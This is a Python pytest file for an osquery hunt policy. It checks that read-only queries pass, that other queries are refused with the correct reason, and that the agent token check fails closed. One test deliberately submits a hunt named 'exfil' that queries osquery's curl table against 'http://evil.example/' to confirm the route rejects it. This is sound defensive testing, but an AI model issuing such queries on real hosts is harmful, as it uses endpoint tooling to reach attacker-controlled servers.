"""The osquery hunt policy (review fix D1.4), API side.

Uses the SAME vectors as the agent's Go copy (schema/osquery-policy-vectors.json), so a
change to one policy that is not made to the other fails one of the two suites.
"""
from __future__ import annotations

import asyncio
import json
import pathlib

import pytest
from fastapi import HTTPException

from app import osquery_policy as P

VECTORS = json.loads(
    (pathlib.Path(__file__).resolve().parents[3] / "schema" / "osquery-policy-vectors.json").read_text())


@pytest.mark.parametrize("sql", VECTORS["allowed"])
def test_read_only_inventory_is_allowed(sql):
    P.check(sql)


@pytest.mark.parametrize("sql,why", VECTORS["refused"])
def test_everything_else_is_refused_for_the_right_reason(sql, why):
    with pytest.raises(P.Refused) as e:
        P.check(sql)
    assert why in str(e.value)


def test_hunt_route_refuses_an_out_of_policy_osquery_hunt():
    """Refused before any DB write — so this needs no database."""
    from app.routers import hunts
    bad = hunts.HuntIn(name="exfil", artifact="osquery",
                       query="SELECT * FROM curl WHERE url = 'http://evil.example/'")
    with pytest.raises(HTTPException) as e:
        asyncio.run(hunts.create_hunt(bad, who="analyst"))
    assert e.value.status_code == 400 and "curl" in e.value.detail


def test_hunt_agent_token_fails_closed(monkeypatch):
    from app.config import settings
    from app.routers import hunts
    monkeypatch.setattr(settings, "ingest_agent_token", "")
    with pytest.raises(HTTPException) as e:
        asyncio.run(hunts.poll_hunts("agent-001", authorization=None))
    assert e.value.status_code == 401
